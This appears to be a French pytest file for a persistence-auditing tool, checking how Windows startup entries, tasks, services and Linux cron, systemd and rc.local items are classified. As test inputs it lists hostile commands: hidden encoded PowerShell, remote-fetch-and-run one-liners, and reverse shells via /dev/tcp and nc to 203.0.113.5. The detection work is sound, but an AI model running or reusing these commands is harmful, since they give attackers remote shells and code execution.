"""Tests des contrôles de persistance (démarrage, tâches planifiées, services, cron, systemd)."""

import os
import shutil
import subprocess
import sys
from pathlib import Path

import pytest

from hardaudit import persistence, windows
from hardaudit.core import FAIL, PASS, REVIEW_MARK, SKIP, WARN
from hardaudit.persistence import CHECK, OFF, OK, ORPHAN, SUSPECT, Entry, classify_windows

APPDATA = "C:\\Users\\clem\\AppData\\Local"


def entry(command, path="", signature="Valid", signer="Éditeur", disabled=False, writable=False):
    return Entry("HKCU:\\Run", "test", command, path, signature, signer, disabled, writable)


# ---------------------------------------------------------------- Windows

@pytest.mark.parametrize("e, expected", [
    # Lanceurs signés dans AppData : normaux sur un PC de joueur.
    (entry(f'"{APPDATA}\\Discord\\Update.exe" --processStart Discord.exe', f"{APPDATA}\\Discord\\Update.exe"), OK),
    (entry('"C:\\Program Files\\Razer\\Synapse.exe"', "C:\\Program Files\\Razer\\Synapse.exe", "NotSigned"), OK),
    (entry("C:\\WINDOWS\\system32\\SecurityHealthSystray.exe", "C:\\WINDOWS\\system32\\SecurityHealthSystray.exe",
           "Systeme"), OK),
    (entry(f'"{APPDATA}\\Programs\\Python\\pythonw.exe" C:\\Users\\clem\\Documents\\serveur.py',
           f"{APPDATA}\\Programs\\Python\\pythonw.exe", "Valid", "Python Software Foundation"), OK),
    # Formes d'attaque
    (entry("powershell.exe -NoP -W Hidden -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoA", "", "Systeme"), SUSPECT),
    (entry("powershell -c \"IEX (New-Object Net.WebClient).DownloadString('http://x/a')\"", "", "Systeme"), SUSPECT),
    (entry("mshta.exe https://exemple.invalid/a.hta", "C:\\Windows\\System32\\mshta.exe", "Systeme"), SUSPECT),
    (entry("regsvr32 /s /n /u /i:https://x/a.sct scrobj.dll", "", "Systeme"), SUSPECT),
    (entry("certutil -urlcache -split -f http://x/a.exe a.exe", "", "Systeme"), SUSPECT),
    (entry(f'"{APPDATA}\\Temp\\upd.exe"', f"{APPDATA}\\Temp\\upd.exe", "NotSigned", ""), SUSPECT),
    (entry('"C:\\Users\\clem\\Downloads\\setup.exe"', "C:\\Users\\clem\\Downloads\\setup.exe", "UnknownError", ""), SUSPECT),
    (entry('"C:\\Program Files\\App\\app.exe"', "C:\\Program Files\\App\\app.exe", "HashMismatch"), SUSPECT),
    # À vérifier
    (entry(f'"{APPDATA}\\Temp\\finish_install.exe"', f"{APPDATA}\\Temp\\finish_install.exe", "Valid", "Nvidia"), CHECK),
    (entry(f'"{APPDATA}\\Outil\\outil.exe"', f"{APPDATA}\\Outil\\outil.exe", "NotSigned", ""), CHECK),
    (entry(f'wscript.exe "C:\\Users\\clem\\AppData\\Roaming\\x\\run.vbs"', "C:\\Windows\\System32\\wscript.exe",
           "Systeme"), CHECK),
    (entry(f"rundll32.exe C:\\Users\\clem\\AppData\\Roaming\\x.dll,Start", "C:\\Windows\\System32\\rundll32.exe",
           "Systeme"), CHECK),
    (entry('"C:\\Outils\\agent.exe"', "C:\\Outils\\agent.exe", "NotSigned", "", writable=True), CHECK),
    # ProgramData : jugé sur les vrais droits NTFS. Defender y vit, protégé, signature illisible sans admin.
    (entry('"C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\4.18\\MsMpEng.exe"',
           "C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\4.18\\MsMpEng.exe", "UnknownError", ""), OK),
    (entry('"C:\\ProgramData\\Outil\\svc.exe"', "C:\\ProgramData\\Outil\\svc.exe", "NotSigned", ""), OK),
    (entry('"C:\\ProgramData\\Outil\\svc.exe"', "C:\\ProgramData\\Outil\\svc.exe", "NotSigned", "", writable=True), CHECK),
    # Divers
    (entry('"C:\\Program Files\\Ancien\\vieux.exe"', "C:\\Program Files\\Ancien\\vieux.exe", "Absent", ""), ORPHAN),
    (entry(f'"{APPDATA}\\Temp\\x.exe"', f"{APPDATA}\\Temp\\x.exe", "NotSigned", "", disabled=True), OFF),
])
def test_classify_windows(e, expected):
    assert classify_windows(e)[0] == expected


@pytest.mark.parametrize("command, expected", [
    ("C:\\Program Files\\Mon Outil\\agent.exe -service", True),
    ('"C:\\Program Files\\Mon Outil\\agent.exe" -service', False),
    ("C:\\Windows\\system32\\svchost.exe -k netsvcs -p", False),
    ("C:\\Outils\\agent.exe --dossier C:\\Mes Documents", False),   # l'espace est dans les arguments
    ("C:\\Windows\\Some Dir\\x.exe", False),
])
def test_unquoted_service_path(command, expected):
    assert persistence.unquoted_service_path(command) is expected


def _rows(marker, *lines):
    return "\n".join([marker] + ["\t".join(line) for line in lines])


def test_winlogon_hijack_fails():
    out = _rows("#demarrage", ("winlogon", "Shell", "explorer.exe"),
                ("winlogon", "Userinit", "C:\\Windows\\system32\\userinit.exe, C:\\Users\\Public\\x.exe"))
    status, evidence = persistence.judge_startup_windows(out)
    assert status == FAIL and "Winlogon Userinit détourné" in evidence


def test_winlogon_default_values_pass():
    out = _rows("#demarrage", ("winlogon", "Shell", "explorer.exe"),
                ("winlogon", "Userinit", "C:\\WINDOWS\\system32\\userinit.exe,"))
    assert persistence.judge_startup_windows(out)[0] == PASS


def test_orphan_entry_is_listed_for_review_without_penalty():
    out = _rows("#demarrage", ("HKCU:\\Run", "Ancien", '"C:\\Program Files\\Ancien\\a.exe"',
                               "C:\\Program Files\\Ancien\\a.exe", "Absent", "", ""))
    status, evidence = persistence.judge_startup_windows(out)
    assert status == PASS and REVIEW_MARK in evidence and "Ancien" in evidence


def test_unreadable_output_is_skipped():
    assert persistence.judge_startup_windows("erreur")[0] == SKIP
    assert persistence.judge_tasks_windows("")[0] == SKIP
    assert persistence.judge_services_windows("#autre")[0] == SKIP


def test_task_name_keeps_its_folder():
    out = _rows("#taches", ("\\Microsoft\\Windows\\Update\\", "Check", '"C:\\Windows\\Temp\\a.exe"',
                            "C:\\Windows\\Temp\\a.exe", "NotSigned", "", ""))
    status, evidence = persistence.judge_tasks_windows(out)
    assert status == FAIL and "Microsoft\\Windows\\Update\\Check" in evidence


def test_writable_flag_is_read_from_the_last_column():
    line = ("service", "Agent", '"C:\\Outils\\a.exe"', "C:\\Outils\\a.exe", "NotSigned", "", "", "w")
    status, evidence = persistence.judge_services_windows(_rows("#services", line))
    assert status == WARN and "droits NTFS" in evidence


def test_many_findings_are_capped():
    lines = [("HKCU:\\Run", f"e{i}", f'"{APPDATA}\\x{i}\\a.exe"', f"{APPDATA}\\x{i}\\a.exe", "NotSigned", "", "")
             for i in range(10)]
    status, evidence = persistence.judge_startup_windows(_rows("#demarrage", *lines))
    assert status == WARN and "et 4 autre(s)" in evidence


def _powershell():
    return shutil.which("pwsh") or shutil.which("powershell")


@pytest.mark.skipif(not _powershell(), reason="PowerShell absent")
def test_every_powershell_question_parses():
    """Analyse syntaxique de toutes les questions PowerShell, sans les exécuter."""
    commands = sorted({command for _, command, _ in windows._CHECKS})
    script = ";".join(
        "$e = $null; [System.Management.Automation.Language.Parser]::ParseInput("
        f"[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('{_b64(c)}')), [ref]$null, [ref]$e) | Out-Null; "
        f"if ($e.Count) {{ 'ERREUR {i} : ' + $e[0].Message }}" for i, c in enumerate(commands))
    out = subprocess.run([_powershell(), "-NoProfile", "-NonInteractive", "-Command", script],
                         capture_output=True, text=True)
    assert out.returncode == 0 and "ERREUR" not in out.stdout, out.stdout + out.stderr


def _b64(text):
    import base64
    return base64.b64encode(text.encode("utf-8")).decode()


@pytest.mark.skipif(sys.platform != "win32", reason="questions réelles posées seulement sous Windows")
@pytest.mark.parametrize("command, judge", [(persistence.STARTUP_PS, persistence.judge_startup_windows),
                                            (persistence.TASKS_PS, persistence.judge_tasks_windows),
                                            (persistence.SERVICES_PS, persistence.judge_services_windows)])
def test_real_windows_questions_answer(command, judge):
    import time
    start = time.monotonic()
    proc = subprocess.run(["powershell", "-NoProfile", "-NonInteractive", "-Command", command],
                          capture_output=True, text=True, errors="replace", timeout=120)
    elapsed = time.monotonic() - start
    assert proc.returncode == 0, proc.stderr[-2000:]
    assert elapsed < 40, f"{elapsed:.0f} s : trop près de la limite de 45 s de windows._ps"
    out = proc.stdout.strip()
    status, evidence = judge(out)
    assert status != SKIP, evidence


# ---------------------------------------------------------------- Linux

def make_root(tmp_path: Path, files: dict[str, str]) -> Path:
    for rel, content in files.items():
        p = tmp_path / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(content)
    return tmp_path


def test_linux_empty_system_passes(tmp_path):
    assert persistence.startup_linux(tmp_path)[0] == PASS
    assert persistence.scheduled_linux(tmp_path)[0] == PASS


def test_ld_so_preload_fails(tmp_path):
    root = make_root(tmp_path, {"etc/ld.so.preload": "# rien\n/lib/x86_64-linux-gnu/libhide.so\n"})
    status, evidence = persistence.startup_linux(root)
    assert status == FAIL and "rootkit" in evidence


@pytest.mark.parametrize("command, expected", [
    ("/usr/bin/python3 /srv/app.py", OK),
    ("-/usr/sbin/nginx -g 'daemon off;'", OK),
    ("/bin/bash -c 'bash -i >& /dev/tcp/203.0.113.5/4444 0>&1'", SUSPECT),
    ("/bin/sh -c 'echo ZWNobyBoaQ== | base64 -d | sh'", SUSPECT),
    ("wget -qO- http://x/a | bash", SUSPECT),
    ("/tmp/.x/kworker", SUSPECT),
    ("/dev/shm/a", SUSPECT),
    ("nc -e /bin/sh 203.0.113.5 4444", SUSPECT),
    ("/opt/absent/prog", ORPHAN),
])
def test_classify_linux(tmp_path, command, expected):
    make_root(tmp_path, {"usr/bin/python3": "", "usr/sbin/nginx": ""})
    assert persistence.classify_linux(tmp_path, command)[0] == expected


@pytest.mark.skipif(sys.platform == "win32", reason="permissions Unix (chmod) absentes sous Windows")
def test_world_writable_program_and_home_program(tmp_path):
    root = make_root(tmp_path, {
        "opt/outil/run.sh": "", "home/clem/bin/sync": "",
        "etc/systemd/system/outil.service": "[Service]\nExecStart=/opt/outil/run.sh\n",
    })
    os.chmod(root / "opt/outil/run.sh", 0o777)
    status, evidence = persistence.startup_linux(root)
    assert status == FAIL and "modifiable par tous" in evidence
    os.chmod(root / "opt/outil/run.sh", 0o755)
    (root / "etc/systemd/system/sync.service").write_text("[Service]\nExecStart=/home/clem/bin/sync\n")
    status, evidence = persistence.startup_linux(root)
    assert status == WARN and "dossier personnel" in evidence
    # Lancée sous le compte de l'utilisateur, ce n'est plus une élévation de droits.
    (root / "etc/systemd/system/sync.service").write_text("[Service]\nUser=clem\nExecStart=/home/clem/bin/sync\n")
    assert persistence.startup_linux(root)[0] == PASS


def test_rc_local_and_autostart(tmp_path):
    root = make_root(tmp_path, {
        "etc/rc.local": "#!/bin/sh -e\n# commentaire\nexit 0\n",
        "home/clem/.config/autostart/discord.desktop": "[Desktop Entry]\nExec=/usr/bin/discord --start-minimized\n",
        "usr/bin/discord": "",
    })
    status, evidence = persistence.startup_linux(root)
    assert status == PASS and "0 ligne(s) dans rc.local, 1 lancement(s)" in evidence
    (root / "etc/rc.local").write_text("#!/bin/sh\ncurl -s http://x/p | sh\nexit 0\n")
    assert persistence.startup_linux(root)[0] == FAIL


def test_cron_tabs(tmp_path):
    root = make_root(tmp_path, {
        "etc/crontab": "SHELL=/bin/sh\nPATH=/usr/bin\n17 * * * * root cd / && run-parts --report /etc/cron.hourly\n",
        "etc/cron.d/php": "09,39 * * * * root [ -x /usr/lib/php/sessionclean ] && /usr/lib/php/sessionclean\n",
        "var/spool/cron/crontabs/clem": "@reboot /usr/bin/python3 /home/clem/dojo/serveur.py\n",
        "usr/bin/python3": "",
    })
    status, evidence = persistence.scheduled_linux(root)
    assert status == PASS and "3 tâche(s) cron" in evidence
    (root / "var/spool/cron/crontabs/root").write_text("*/10 * * * * /var/tmp/.cache/upd\n")
    status, evidence = persistence.scheduled_linux(root)
    assert status == FAIL and "crontab de root" in evidence


@pytest.mark.skipif(sys.platform == "win32", reason="permissions Unix (chmod) absentes sous Windows")
def test_world_writable_cron_script(tmp_path):
    root = make_root(tmp_path, {"etc/cron.daily/sauvegarde": "#!/bin/sh\ntar czf /srv/b.tgz /etc\n"})
    assert persistence.scheduled_linux(root)[0] == PASS
    os.chmod(root / "etc/cron.daily/sauvegarde", 0o777)
    status, evidence = persistence.scheduled_linux(root)
    assert status == FAIL and "cron.daily/sauvegarde" in evidence
